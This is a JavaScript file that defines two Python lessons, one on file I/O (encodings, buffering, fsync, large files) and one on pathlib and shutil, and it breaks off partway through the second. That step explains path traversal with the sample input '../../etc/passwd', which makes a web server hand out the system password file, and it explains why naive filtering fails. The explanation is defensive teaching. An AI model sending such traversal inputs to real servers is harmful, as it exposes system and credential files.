import { lesson } from '../mk.js';

export default {
/* == files-text-binary == */
'files-text-binary': lesson({
  min: 30,
  learn: ["Say what open() really returns: three layers","Choose text or binary mode for the right reason","Name the encoding and the line ending explicitly","Explain when written data is really on the disk","Read files that are bigger than the memory","Predict what tell, seek and append mode do"],
  met: ["Input", "Operation", "Result"],
  boxes: [["code","Your code","code","str or bytes"],["text","TextIOWrapper","doc","decodes, line endings"],["buf","Buffer","layers","collects bytes"],["disk","System and disk","db","file descriptor, cache"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "The empty log", h: "Where did the last lines go?", 
      p: ["We are building a small backup tool named `keep`. It copies files and writes a line into `keep.log` for each one. One night the power fails. In the morning the log ends in the middle of a word, and 300 files are missing in it although they were copied. On the colleague’s Windows computer the same log shows `MÃ¼ller` instead of `Müller`. And with a video of 30 GB the tool ate the whole memory and was stopped by the system.",
          "Three errors, one cause: `open`, `write` and `read` look so simple that nobody asks what lies behind them. Between `f.write(\"done\")` and the magnetic or flash cells there are at least four stations, and at each one data can wait or change. In this lesson we go down these stations one by one. After that you know for each line of your program where the data is at this moment, and what has to happen so that it survives a crash."],
      c: ["key","write() hands data over to the next layer. It does not say that it is on the disk."], bad: ["buf"], o: {"mem":{"l":"The empty log","c":["f.write(\"done\")","wait in the buffer, power fails","the line is gone"],"hl":[2]}},
      f: [["buf","mem","bad","wait in the buffer, power fails"]], note: "300 files copied, 300 lines not in the log", m: ["f.write(\"done\")","wait in the buffer, power fails","the line is gone"] },
    { tag: "THEORY", n: "Three layers", h: "What does open() give back?", 
      p: ["`open(\"keep.log\")` returns not one object but three, stacked. At the bottom a `FileIO`: it knows only the file descriptor, a number from the operating system, and each of its calls is a real system call. Above it a `BufferedReader` or `BufferedWriter`: it collects bytes, so that not every small `write` becomes a system call. On top a `TextIOWrapper`: it turns `bytes` into `str` and back and takes care of the line endings.",
          "You can look at the layers: `f.buffer` is the middle one, `f.buffer.raw` the lowest one. With `\"rb\"` the top layer is missing, you talk directly to the buffer and get `bytes`. With `buffering=0`, allowed only in binary mode, the buffer is missing too. The whole module `io` is built like this, so `io.StringIO` and `io.BytesIO` can take the place of a file: they have the same methods, but the data lies in memory. That is handy in tests."],
      c: ["key","FileIO talks to the system, the buffer collects bytes, TextIOWrapper makes text of them."], on: ["text"], o: {"mem":{"l":"Three layers","c":["open(\"keep.log\")","TextIOWrapper over BufferedReader over FileIO","f, f.buffer, f.buffer.raw"],"hl":[2]}},
      f: [["text","mem","good","TextIOWrapper over BufferedReader over FileIO"]], note: "f.read() → str   f.buffer.read() → bytes   f.buffer.raw.fileno() → 3", m: ["open(\"keep.log\")","TextIOWrapper over BufferedReader over FileIO","f, f.buffer, f.buffer.raw"],
      table: [["Call","You get","Layers"],["`open(p)`","`str`","all three"],["`open(p, \"rb\")`","`bytes`","buffer and FileIO"],["`open(p, \"rb\", buffering=0)`","`bytes`","only FileIO"]] },
    { tag: "CONCEPT", n: "Text or binary", h: "When do I need the b?", 
      p: ["On the disk there are only bytes. “Text file” is a promise that these bytes are meant to be characters in some encoding. If you want to work with the characters, search a word, split lines, take text mode. If you only pass the content on, copy it, calculate a hash, send it over the network, or if it is a picture, a ZIP or a database, take binary mode. Then nothing is interpreted, and nothing can be changed by mistake.",
          "For `keep` this means: the log is text, the copied files are always bytes, even if they are called `.txt`. We do not know in which encoding they were written, and it is none of our business. In doubt binary is the safer choice: what comes in goes out in the same way. With text mode an unknown byte leads to a `UnicodeDecodeError`, and a line ending may silently become another one. Both types never mix: `f.write(\"x\")` in a binary file is a `TypeError`."],
      c: ["key","Do you want the characters? Text. Do you only pass it on? Binary."], on: ["text"], o: {"mem":{"l":"Text or binary","c":["copy photo.jpg","open(…, \"rb\") and \"wb\"","the same bytes, no encoding"],"hl":[2]}},
      f: [["text","mem","good","open(…, \"rb\") and \"wb\""]], note: "open(src, \"rb\") → b'\\xff\\xd8\\xff\\xe0…'", m: ["copy photo.jpg","open(…, \"rb\") and \"wb\"","the same bytes, no encoding"] },
    { tag: "CONCEPT", n: "Encoding", h: "Why does it say MÃ¼ller?", v: "Python 3.15", 
      p: ["`ü` in UTF-8 is two bytes, `C3 BC`. Whoever reads these two bytes as cp1252, the old Windows table, sees `Ã¼`. The file is fine, it was read with the wrong table. Until Python 3.14 `open` without `encoding` takes the setting of the computer: UTF-8 on Linux and macOS, often cp1252 on Windows. So the same program writes different files. Since 3.15 UTF-8 is the default everywhere. As long as somebody runs your code on 3.14, write `encoding=\"utf-8\"` each time.",
          "With foreign files you have to know the encoding, guessing is only a makeshift. If a file begins with an invisible sign, `\\ufeff`, Excel or Notepad wrote a mark at the front, take `utf-8-sig`. And decide what happens with bytes that do not fit: `errors=\"strict\"` stops, that is the default and right for data. `errors=\"replace\"` puts `�` there and destroys. `errors=\"surrogateescape\"` keeps the strange byte so that it can be written back unchanged."],
      c: ["warn","Text mode without encoding= is a different program on each computer up to 3.14."], bad: ["text"], o: {"mem":{"l":"Encoding","c":["bytes C3 BC","read as cp1252 instead of UTF-8","Ã¼"],"hl":[2]}},
      f: [["text","mem","bad","read as cp1252 instead of UTF-8"]], note: "open(\"keep.log\", encoding=\"utf-8\")", m: ["bytes C3 BC","read as cp1252 instead of UTF-8","Ã¼"] },
    { tag: "CONCEPT", n: "Line endings", h: "Why does the file grow on Windows?", 
      p: ["Linux and macOS end a line with `\\n`, one byte. Windows uses `\\r\\n`, two bytes. Text mode hides this: when reading, `\\r\\n` and a lone `\\r` become `\\n`. When writing, `\\n` becomes the ending of the system. So a program that writes `\"a\\n\"` produces two bytes on Linux and three on Windows. Hashes differ, a shell script with `\\r` at the end of a line does not start on Linux, and Git shows each line as changed.",
          "You control it with `newline`. `newline=\"\\n\"` when writing: exactly what you write, the same on all systems. `newline=\"\"` when reading: nothing is translated, you get to see the `\\r\\n`. The module `csv` demands exactly this, since there a line break may stand inside a field. Without `newline=\"\"` you get empty lines between the rows on Windows, one of the most frequent questions on the internet about `csv`. For files that others read I recommend: `encoding=\"utf-8\", newline=\"\\n\"`."],
      c: ["key","For files that leave your computer: encoding=\"utf-8\", newline=\"\\n\"."], on: ["text"], o: {"mem":{"l":"Line endings","c":["write \"a\\n\" on Windows","\\n becomes \\r\\n","3 bytes instead of 2"],"hl":[2]}},
      f: [["text","mem","good","\\n becomes \\r\\n"]], note: "open(p, \"w\", encoding=\"utf-8\", newline=\"\\n\")", m: ["write \"a\\n\" on Windows","\\n becomes \\r\\n","3 bytes instead of 2"] },
    { tag: "THEORY", n: "The buffer", h: "When does write really write?", 
      p: ["A system call costs around a microsecond, a thousand times as much as an addition. So the buffer collects bytes and passes them on only when it is full. Since Python 3.14 it holds 128 KiB, before that it was 8 KiB. A log line has 60 bytes: so about 2,000 lines fit in before the system sees anything. Somebody who looks into the file with `tail -f` sees nothing for a long time and then a lot at once, often cut in the middle of a line.",
          "Four things empty the buffer: it is full, you call `f.flush()`, you close the file, or the program ends normally. With `buffering=1` in text mode it is emptied after each line, good for logs. If the program is killed hard, `kill -9` or `os._exit`, the content of the buffer is lost, because it lies in the memory of your process. That is the first half of our missing 300 lines. And it is the reason why `with` is not only nice: it guarantees the `close`."],
      c: ["key","What lies in the buffer dies with the process. with, flush or buffering=1 get it out."], on: ["buf"], o: {"mem":{"l":"The buffer","c":["2,000 lines of 60 bytes","collected in 128 KiB","one system call"],"hl":[2]}},
      f: [["buf","mem","good","collected in 128 KiB"]], note: "open(\"keep.log\", \"a\", buffering=1, encoding=\"utf-8\")", m: ["2,000 lines of 60 bytes","collected in 128 KiB","one system call"] },
    { tag: "THEORY", n: "fsync", h: "Is it on the disk after flush?", 
      p: ["No. `flush` hands the bytes over to the operating system, and that puts them into its own cache. It writes them to the disk seconds later, when it suits it. For other programs the data is there now, they read it from the same cache. If only your process crashes, nothing is lost any more. But if the power fails or the kernel stops, whatever was still in the cache is gone. Only `os.fsync(f.fileno())` waits until the drive reports that it has it.",
          "This waiting is expensive: from a tenth of a millisecond on a fast SSD to ten milliseconds on a rotating disk. Databases do it at each commit, and that is why single inserts are slow. `keep` does not need it for each log line, but once at the end, before it reports “backup finished”. The order is important: first `f.flush()`, then `os.fsync(f.fileno())`. The other way round you secure an old state, and your last lines still lie in the buffer of Python."],
      c: ["key","flush survives the crash of the program, fsync the crash of the computer."], on: ["disk"], o: {"mem":{"l":"fsync","c":["f.flush(), then power failure","the data was only in the system’s cache","gone, fsync was missing"],"hl":[2]}},
      f: [["disk","mem","good","the data was only in the system’s cache"]], note: "f.flush(); os.fsync(f.fileno())", m: ["f.flush(), then power failure","the data was only in the system’s cache","gone, fsync was missing"],
      table: [["After …","Survives a crash of the program","Survives a power failure"],["`write`","no","no"],["`flush` or `close`","yes","not certain"],["`flush` + `os.fsync`","yes","yes"]] },
    { tag: "PROBLEM", n: "30 GB in memory", h: "How do I read a big file?", 
      p: ["`f.read()` without a number fetches everything. For a configuration file that is right, for a video of 30 GB it is the end of the program. `f.readlines()` is no better, since it builds a list of all lines, and each `str` costs around 50 bytes extra. For text the file itself is the solution: `for line in f:` holds only one line at a time. It is the shortest form and also the fastest one.",
          "For bytes read in pieces: `while chunk := f.read(1024 * 1024):`. At the end of the file `read` returns `b\"\"`, that is false, and the loop ends. One MiB is a good size, bigger ones hardly bring anything. Careful with files “with a single line”, such as a JSON export of 8 GB without a break: there `for line in f` fetches everything too. And for a hash you need no loop of your own, `hashlib.file_digest(f, \"sha256\")` does it since 3.11."],
      c: ["key","Text line by line, bytes piece by piece. The memory then no longer depends on the size."], bad: ["code"], o: {"mem":{"l":"30 GB in memory","c":["30 GB video","read(1 MiB) in a loop","1 MiB of memory"],"hl":[2]}},
      f: [["code","mem","bad","read(1 MiB) in a loop"]], note: "while chunk := f.read(1024 * 1024): out.write(chunk)", m: ["30 GB video","read(1 MiB) in a loop","1 MiB of memory"] },
    { tag: "CONCEPT", n: "Modes", h: "w, a, x, r+: what is the difference?", 
      p: ["`\"r\"` reads, the file must exist. `\"w\"` writes and empties the file at once, already at `open`, not at the first `write`. So whoever opens the wrong file with `w` has lost it. `\"a\"` writes always at the end, even if you jumped somewhere else before. `\"x\"` creates and fails with `FileExistsError` if there is one already; that is the right choice when nothing may be overwritten. `\"r+\"` reads and writes without emptying.",
          "For the log `a` is right, also because the system itself sets the position to the end at each write. So two processes do not overwrite each other’s lines on a local disk, as long as each line goes down in a single call. For the backup `x` is right: if the target is there already, `keep` should ask instead of overwriting. `x` checks and creates in one step. The variant with `if not path.exists():` leaves a gap in which another process can create the file."],
      c: ["key","w empties at open. If nothing may be lost, take x."], on: ["code"], o: {"mem":{"l":"Modes","c":["open(\"backup.zip\", \"x\")","exists already","FileExistsError, nothing overwritten"],"hl":[2]}},
      f: [["code","mem","good","exists already"]], note: "with open(\"backup.zip\", \"xb\") as f: …", m: ["open(\"backup.zip\", \"x\")","exists already","FileExistsError, nothing overwritten"] },
    { tag: "CONCEPT", n: "Position", h: "What do seek and tell mean?", 
      p: ["An open file has a position, like a bookmark. Reading and writing move it on. In binary mode it is simply the number of bytes from the start: `f.seek(0)` goes to the beginning, `f.seek(-100, os.SEEK_END)` to 100 bytes before the end. So `keep` can show the last lines of a log of 5 GB without reading the rest: jump to the end, fetch a piece, split it into lines. That takes the same time for each size of file.",
          "In text mode it is more difficult, since a character has between one and four bytes. `tell()` there gives an opaque number that you may only hand back to `seek()`, do not calculate with it. Jumping relative to the end is not allowed except for `seek(0, 2)`. Whoever has read a file to the end and reads again gets an empty text, no error: the bookmark stands at the end. A `seek(0)` helps, or better opening it anew."],
      c: ["key","In binary mode the position is a number of bytes, in text mode only a sign for seek."], on: ["buf"], o: {"mem":{"l":"Position","c":["read(), then read() again","the position stands at the end","'' the second time"],"hl":[2]}},
      f: [["buf","mem","good","the position stands at the end"]], note: "f.seek(-4096, os.SEEK_END); tail = f.read().splitlines()[-10:]", m: ["read(), then read() again","the position stands at the end","'' the second time"] },
    { tag: "TRADE-OFF", n: "Whole file or stream", h: "read_text() or a loop?", 
      p: ["For small files there is nothing shorter than `Path(\"conf.toml\").read_text(encoding=\"utf-8\")`. It opens, reads, and closes. You have the whole text and can go through it several times. For everything whose size you do not determine, uploads, logs, exports, the loop is better: it works with one kilobyte and with a hundred gigabytes. Functions should take an open file or an iterable of lines instead of a path. Then you test them with `io.StringIO` or a list.",
          "The speed is often judged wrongly. Reading a file that is still in the cache of the system runs at gigabytes per second. The expensive part is then your Python code per line. So work in binary mode if you only search or count: `line.startswith(b\"ERROR\")` saves the decoding. And let C do the work where you can: `shutil.copyfile` uses special system calls that copy in the kernel, without the bytes ever arriving in Python."],
      c: ["key","If you know the size and it is small: read_text. If others determine it: stream."], on: ["code"], o: {"mem":{"l":"Whole file or stream","c":["def errors(lines): …","gets a file, a StringIO or a list","testable without a disk"],"hl":[2]}},
      f: [["code","mem","good","gets a file, a StringIO or a list"]], note: "sum(line.startswith(b\"ERROR\") for line in open(p, \"rb\"))", m: ["def errors(lines): …","gets a file, a StringIO or a list","testable without a disk"] },
    { tag: "INTERVIEW", n: "Is it saved?", h: "“What happens at f.write()?”", 
      p: ["Go down the layers: the `TextIOWrapper` encodes the characters and translates line endings, the bytes go into the buffer of Python. When it is full, or with `flush` and `close`, `write` is called in the operating system. That puts them into the page cache and writes them to the drive later. `fsync` waits for this. Then say what gets lost in which case: a killed process loses the Python buffer, a power failure the page cache as well.",
          "Follow-ups: “Is close enough?” Against a crash of the program, yes, against a power failure not certainly. “How do you count the lines of a 50 GB file?” With a loop over the file in binary mode, constant memory. “Why does it work on Linux and not on Windows?” Encoding and line endings, name both explicitly. “How do you prevent a half-written file?” Write a temporary one and rename it, that is the lesson after the next. “Two processes write one log?” Append mode, one call per line, or better one process that collects."],
      c: ["key","Layer by layer, and for each one: what is lost here in a crash?"], on: ["disk"], o: {"mem":{"l":"Is it saved?","c":["“Is it saved after write?”","buffer → page cache → drive","only after flush and fsync"],"hl":[2]}},
      f: [["disk","mem","good","buffer → page cache → drive"]], note: "str → bytes → buffer → write() → page cache → fsync → drive", m: ["“Is it saved after write?”","buffer → page cache → drive","only after flush and fsync"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["`open` stacks three layers: text, buffer, system. Each one has its own task, and each one can hold something back. Choose text mode only if you want the characters, and then name `encoding` and, for writing, `newline`. Always open with `with`. Read what may become large line by line or piece by piece. `x` protects existing files, `a` always writes at the end.",
          "What was written waits in two places: in the buffer of your process and in the cache of the system. `flush` empties the first, `fsync` the second. Our three errors are thereby explained: the missing lines waited in the buffer, `MÃ¼ller` was the wrong table, and the video wanted to be read as a whole. In the next lesson we deal with the paths: how `keep` finds the files at all."],
      c: ["key","Name encoding and newline, use with, read in pieces, and know where the data waits."], on: ["code"], o: {"mem":{"l":"The rules","c":["missing lines, MÃ¼ller, no memory","flush, encoding, pieces","three errors, one picture"],"hl":[2]}},
      f: [["code","mem","good","flush, encoding, pieces"]], note: "with open(p, \"a\", encoding=\"utf-8\", newline=\"\\n\", buffering=1) as log: …", m: ["missing lines, MÃ¼ller, no memory","flush, encoding, pieces","three errors, one picture"],
      table: [["Situation","Do this"],["text for others","`encoding=\"utf-8\", newline=\"\\n\"`"],["copy, hash, pictures","`\"rb\"` and `\"wb\"`"],["a log","`\"a\", buffering=1`"],["nothing may be overwritten","`\"x\"`"],["must survive a power failure","`flush()`, then `os.fsync()`"],["size unknown","loop over lines or `read(1 << 20)`"]] },
  ],
  code: { title: 'PYTHON', name: "layers.py", src: `# Look into the layers: what waits where?
import io
import os
import tempfile

folder = tempfile.mkdtemp()
path = os.path.join(folder, "keep.log")

f = open(path, "w", encoding="utf-8", newline="\\n")
print(type(f).__name__, "->", type(f.buffer).__name__, "->", type(f.buffer.raw).__name__)
f.write("Müller\\n")
print("after write:", os.path.getsize(path), "bytes in the file")
f.flush()
print("after flush:", os.path.getsize(path), "bytes for", len("Müller\\n"), "characters")
os.fsync(f.fileno())                                   # now the drive has it too
f.close()

print(open(path, encoding="cp1252").read().strip(), "| wrong table")
print(open(path, encoding="utf-8").read().strip(), "| right table")

for ending in ("\\n", "\\r\\n"):                          # what each system would write
    raw = io.BytesIO()
    text = io.TextIOWrapper(raw, encoding="utf-8", newline=ending)
    text.write("a\\nb\\n")
    text.flush()
    print(repr(ending), raw.getvalue())

class Counting(io.RawIOBase):                          # a lowest layer that counts the system calls
    calls = 0
    def writable(self):
        return True
    def write(self, data):
        self.calls += 1
        return len(data)

for size in (100, 8192, 131072):
    raw = Counting()
    out = io.BufferedWriter(raw, buffer_size=size)
    for _ in range(10_000):
        out.write(b"x" * 60)
    out.flush()
    print(f"buffer {size:6}: 10000 writes -> {raw.calls} system calls")`, out: `TextIOWrapper -> BufferedWriter -> FileIO
after write: 0 bytes in the file
after flush: 8 bytes for 7 characters
MÃ¼ller | wrong table
Müller | right table
'\\n' b'a\\nb\\n'
'\\r\\n' b'a\\r\\nb\\r\\n'
buffer    100: 10000 writes -> 10000 system calls
buffer   8192: 10000 writes -> 74 system calls
buffer 131072: 10000 writes -> 5 system calls
` },
  codes: [{ title: 'PYTHON', name: "big_files.py", src: `# Constant memory: hash, count, and the last lines of a file of any size
import hashlib
import os
import tempfile
import tracemalloc

path = os.path.join(tempfile.mkdtemp(), "big.log")
with open(path, "w", encoding="utf-8", newline="\\n") as f:
    for i in range(100_000):
        f.write(f"{i:06} {'ERROR' if i % 997 == 0 else 'ok   '} photo_{i}.jpg\\n")
print(os.path.getsize(path) // 1024, "KiB")

def tail(path, n, block=4096):
    """The last n lines, reading from the end only."""
    with open(path, "rb") as f:
        position = f.seek(0, os.SEEK_END)
        data = b""
        while position and data.count(b"\\n") <= n:
            step = min(block, position)
            position = f.seek(position - step)
            data = f.read(step) + data
    return data.decode("utf-8").splitlines()[-n:], len(data)

def peak(function):
    tracemalloc.start()
    result = function()
    size = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()
    return result, "more than 2 MiB" if size > 2 * 1024**2 else "less than 1 MiB" if size < 1024**2 else "between"

def all_at_once():
    with open(path, encoding="utf-8") as f:
        return sum("ERROR" in line for line in f.readlines())

def line_by_line():
    with open(path, "rb") as f:
        return sum(b"ERROR" in line for line in f)

def digest():
    with open(path, "rb") as f:
        return hashlib.file_digest(f, "sha256").hexdigest()[:12]

for function in (all_at_once, line_by_line, digest):
    print(function.__name__, *peak(function))

lines, read = tail(path, 2)
print(lines, "with", read, "bytes read")

try:
    open(path, "x")
except FileExistsError:
    print("x: nothing overwritten")
with open(path, "a+", encoding="utf-8", newline="\\n") as f:
    f.seek(0)
    f.write("the end\\n")                                # a: goes to the end all the same
print(tail(path, 1)[0])`, out: `2821 KiB
all_at_once 101 more than 2 MiB
line_by_line 101 less than 1 MiB
digest cac9aeeba117 less than 1 MiB
['099998 ok    photo_99998.jpg', '099999 ok    photo_99999.jpg'] with 4096 bytes read
x: nothing overwritten
['the end']
` }],
  quiz: [["What survives the hard kill of your program (`kill -9`), but not a power failure?",["What was only passed to write()","What was passed on with flush()","What was secured with fsync()"],1,"flush hands it to the system. Its cache survives your process, but not the power failure."],["When does `open(path, \"w\")` empty the file?",["At the first write","When closing","Already when opening"],2,"That is why a wrong path is so dangerous here. x refuses to overwrite."],["You copy files of unknown content. Which mode?",["Binary: nothing is decoded or changed","Text with errors=\"replace\"","Text with encoding=\"utf-8\""],0,"What is only passed on stays bytes."]],
  cheat: ["Layers: `TextIOWrapper` (str) → `BufferedWriter` (bytes) → `FileIO` (system calls); `f.buffer`, `f.buffer.raw`.","Always: `with open(p, \"w\", encoding=\"utf-8\", newline=\"\\n\") as f:`; the default is UTF-8 only since 3.15.","Buffer: 128 KiB since 3.14; emptied when full, by `flush()`, `close()` and a normal end.","Safe against power failure: `f.flush(); os.fsync(f.fileno())`, in this order.","Modes: `r` read · `w` empties at once · `a` always at the end · `x` only new · `+` both · `b` bytes.","Big files: `for line in f`, `while chunk := f.read(1 << 20)`, `hashlib.file_digest(f, \"sha256\")`.","`newline=\"\"` for csv; `utf-8-sig` for files from Excel; `errors=\"surrogateescape\"` keeps strange bytes.","Position: `f.seek(-n, os.SEEK_END)` only in binary mode; the second `read()` gives an empty result."],
}),
/* == end files-text-binary == */
/* == pathlib-shutil == */
'pathlib-shutil': lesson({
  min: 30,
  learn: ["Work with paths as objects instead of texts","Find files with glob, rglob and walk","Copy, move and delete whole folders safely","Write code that runs on Windows and Linux","Keep foreign paths inside a folder","Say what an operation costs and what it loses"],
  met: ["Input", "Operation", "Result"],
  boxes: [["pure","Pure path","code","only calculates"],["path","Path","user","asks the system"],["tree","Folder tree","layers","glob, walk"],["target","Target","db","copy, move, delete"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Paths as text", h: "Why does the backup land in the wrong place?", 
      p: ["`keep` builds its targets like this: `target + \"/\" + name`. On the first computer that works. On the second one the user writes `D:\\backup\\`, and out comes `D:\\backup\\/photo.jpg`. On the third `name` begins with a slash. Somebody replaces `.jpg` with `.png` by `replace`, and the folder `my.jpgs` gets a new name too. And the line `path.split(\"/\")[-1]` returns on Windows the whole path, since the separators there look different.",
          "Paths look like texts, but they have a structure: a drive, folders, a name, an ending. Whoever works with `+`, `split` and `replace` has to rebuild this structure in each line and forgets a case each time. `pathlib` has it built in. In this lesson `keep` gets a proper heart: find all files of a folder, decide what is new, copy, and clean up old copies, on Windows and on Linux with the same code."],
      c: ["key","A path is a structure with drive, folders, name and ending, not a text with slashes."], bad: ["target"], o: {"mem":{"l":"Paths as text","c":["\"D:\\\\backup\\\\\" + \"/\" + \"photo.jpg\"","join texts","D:\\backup\\/photo.jpg"],"hl":[2]}},
      f: [["target","mem","bad","join texts"]], note: "Path(\"D:/backup\") / \"photo.jpg\"", m: ["\"D:\\\\backup\\\\\" + \"/\" + \"photo.jpg\"","join texts","D:\\backup\\/photo.jpg"] },
    { tag: "CONCEPT", n: "Paths as objects", h: "What can a Path do?", 
      p: ["`Path(\"photos\") / \"2026\" / \"sea.jpg\"` joins, the operator `/` puts in the separator. The parts are attributes: `p.name` is `sea.jpg`, `p.stem` is `sea`, `p.suffix` is `.jpg`, `p.parent` is the folder, `p.parts` a tuple of all parts. To change something, there is `p.with_suffix(\".png\")`, `p.with_name(…)` and `p.with_stem(…)`. Each returns a new path. Paths are immutable, so they can be put into sets and used as keys.",
          "None of this touches the disk. `Path(\"does/not/exist\")` is no error, it is only a calculation. Two traps: with `backup.tar.gz` the `suffix` is only `.gz`, `suffixes` returns both. And if the right side of `/` is absolute, it wins: `Path(\"/data\") / \"/etc\"` is `/etc`. This is intended, but dangerous when the right side comes from outside. Every function of the standard library that wants a path takes a `Path`; for old libraries there is `str(p)`."],
      c: ["key","`/` joins, name, stem, suffix and parent take apart, with_… returns a new path."], on: ["pure"], o: {"mem":{"l":"Paths as objects","c":["Path(\"photos\") / \"sea.jpg\"",".with_suffix(\".png\")","photos/sea.png"],"hl":[2]}},
      f: [["pure","mem","good",".with_suffix(\".png\")"]], note: "p.name  p.stem  p.suffix  p.parent  p.parts", m: ["Path(\"photos\") / \"sea.jpg\"",".with_suffix(\".png\")","photos/sea.png"] },
    { tag: "THEORY", n: "Pure and concrete", h: "Who asks the disk?", 
      p: ["There are two families. `PurePosixPath` and `PureWindowsPath` only calculate, on every system: so on a Linux server you can take apart a path of a Windows customer. `Path` is the one for your own system and adds everything that talks to the disk: `exists()`, `stat()`, `read_text()`, `iterdir()`, `mkdir()`. You recognise it by the brackets: an attribute such as `.name` calculates, a method such as `.exists()` usually asks the system.",
          "The difference matters for `..`. `Path(\"a/../b\")` stays exactly like this, because if `a` is a link to another place, `a/..` is not the folder you are in. Only `resolve()` goes to the disk, follows the links and returns the real absolute path. `absolute()` only puts the current folder in front. So for comparing two paths take `resolve()`, or `p.samefile(q)`. Paths that differ only in upper and lower case are equal on Windows and different on Linux."],
      c: ["key","Attributes calculate, methods ask the disk. Only resolve() knows where a path really leads."], on: ["path"], o: {"mem":{"l":"Pure and concrete","c":["Path(\"a/../b\")","a may be a link","only resolve() decides"],"hl":[2]}},
      f: [["path","mem","good","a may be a link"]], note: "PureWindowsPath(r\"C:\\a\\b.txt\").name → 'b.txt', on Linux too", m: ["Path(\"a/../b\")","a may be a link","only resolve() decides"] },
    { tag: "CONCEPT", n: "Finding files", h: "glob, rglob or walk?", v: "Python 3.13", 
      p: ["`folder.iterdir()` returns the direct contents. `folder.glob(\"*.jpg\")` filters by a pattern, and `folder.rglob(\"*.jpg\")` goes through all subfolders. `**` in a pattern stands for any number of folders: `glob(\"2026/**/*.jpg\")`. Since 3.13 a `**` at the end also returns files, before that it returned only folders. All of them are generators: they deliver one path after the other, even with a million files, and in no particular order. If the order counts, put `sorted` around it.",
          "`folder.walk()`, since 3.12, gives you a folder at each step: the path, the list of subfolders, the list of files. The clever thing about it: you may change the list of subfolders, and `walk` does not go into what you remove. For `keep` that decides, since `node_modules` and `.git` contain more files than the whole rest. With `rglob` they would all be visited first and thrown away afterwards."],
      c: ["key","One pattern: rglob. Leave out whole branches: walk, and shorten the list of folders."], on: ["tree"], o: {"mem":{"l":"Finding files","c":["project with node_modules","dirs.remove(\"node_modules\")","90,000 files not even visited"],"hl":[2]}},
      f: [["tree","mem","good","dirs.remove(\"node_modules\")"]], note: "for folder, dirs, files in root.walk(): dirs[:] = [d for d in dirs if d not in SKIP]", m: ["project with node_modules","dirs.remove(\"node_modules\")","90,000 files not even visited"] },
    { tag: "CONCEPT", n: "Facts about a file", h: "How do I notice that something has changed?", 
      p: ["`p.stat()` gives size, times and rights in a single system call. `st_size` in bytes, `st_mtime` the time of the last change in seconds, `st_mtime_ns` in nanoseconds without rounding. `keep` compares size and time with the last run: both equal, then the file is taken as unchanged. `git` and `rsync` do the same. It is not a proof, since a program can set the time back. Whoever needs certainty compares hashes, but has to read each file for this.",
          "Each question costs a system call, over a network drive a few milliseconds. `p.exists()`, `p.is_file()` and `p.stat()` in a row are three of them for the same information. One `stat` is enough. When going through large folders `os.scandir` saves most of them, it gets the type together with the name, and `walk` uses it. Since 3.14 `p.info` remembers such answers. But every answer is already old: between `exists()` and `open()` somebody can delete the file."],
      c: ["key","Ask once and keep the answer. And be prepared for it to be no longer true."], on: ["path"], o: {"mem":{"l":"Facts about a file","c":["size and mtime as last time","regard it as unchanged","nothing copied, nothing read"],"hl":[2]}},
      f: [["path","mem","good","regard it as unchanged"]], note: "s = p.stat(); key = (s.st_size, s.st_mtime_ns)", m: ["size and mtime as last time","regard it as unchanged","nothing copied, nothing read"] },
    { tag: "SOLUTION", n: "Copying and moving", h: "Which function takes along what?", v: "Python 3.14", 
      p: ["From `shutil`: `copyfile` copies only the content, `copy` the rights as well, `copy2` also the times. For a backup it is `copy2`, otherwise each copy looks new at the next run. `copytree(src, dst)` does a whole folder, `ignore=shutil.ignore_patterns(\"*.tmp\")` leaves things out, `dirs_exist_ok=True` allows an existing target. Since 3.14 `Path` can do it itself: `p.copy(target)` and `p.copy_into(folder)`, also for whole folders; for the times there is `preserve_metadata=True`.",
          "Moving is two different things. Within a drive only the name is changed, `p.rename`, that takes the same time for 30 GB as for one byte. To another drive everything has to be copied and then deleted; `rename` refuses with an `OSError`, `shutil.move` and `p.move` do it for you. An existing target: `rename` overwrites on Linux without a word and raises an error on Windows. `replace` overwrites on both. So always say which one you mean."],
      c: ["key","Backup: copy2. Move within a drive: only a new name. replace overwrites on every system."], on: ["target"], o: {"mem":{"l":"Copying and moving","c":["p.rename(target), target exists","Linux overwrites, Windows refuses","take replace() or check with x"],"hl":[2]}},
      f: [["target","mem","good","Linux overwrites, Windows refuses"]], note: "shutil.copy2(src, dst)   ·   src.replace(dst)   ·   shutil.move(src, other_drive)", m: ["p.rename(target), target exists","Linux overwrites, Windows refuses","take replace() or check with x"],
      table: [["Function","Content","Rights","Times"],["`shutil.copyfile`","yes","no","no"],["`shutil.copy`","yes","yes","no"],["`shutil.copy2`","yes","yes","yes"]] },
    { tag: "PROBLEM", n: "Deleting", h: "What does rmtree delete?", 
      p: ["`shutil.rmtree(folder)` deletes a folder with everything in it. No recycle bin, no question. The classic accident: `rmtree(base / name)`, and `name` is empty. `base / \"\"` is `base`, and everything is gone. Or `name` begins with `/`. So before each `rmtree` there should be a check in the code: is the path really below the folder that belongs to us, and is it not this folder itself? Two lines that have saved whole companies.",
          "On links `rmtree` is careful: it deletes the link, not what it points to, and refuses if the folder itself is a link. On Windows it often stops at files that are write-protected, for instance from a `.git` folder, or that are still open in another program. There is `onexc=` for this, a function that gets the failing operation and can take away the write protection. For single things: `p.unlink(missing_ok=True)` for files, `p.rmdir()` for empty folders. The latter is the more harmless tool."],
      c: ["warn","rmtree asks nobody. Check first that the path lies below your own folder."], bad: ["target"], o: {"mem":{"l":"Deleting","c":["rmtree(base / name), name is \"\"","base / \"\" is base","everything deleted"],"hl":[2]}},
      f: [["target","mem","bad","base / \"\" is base"]], note: "if not (p != base and p.is_relative_to(base)): raise ValueError(p)", m: ["rmtree(base / name), name is \"\"","base / \"\" is base","everything deleted"] },
    { tag: "PROBLEM", n: "Foreign names", h: "Can ../../etc/passwd come out of a name?", 
      p: ["`keep` gets a web interface: `GET /files/<name>`, and the code does `root / name`. Somebody asks for `../../etc/passwd`. `Path` dutifully joins, and the server delivers the password file. This attack is called path traversal and is among the oldest ones on the web. `replace(\"..\", \"\")` does not help, since `....//` becomes `../`. An absolute name replaces the whole path anyway, and on Windows there are drives and backslashes in addition.",
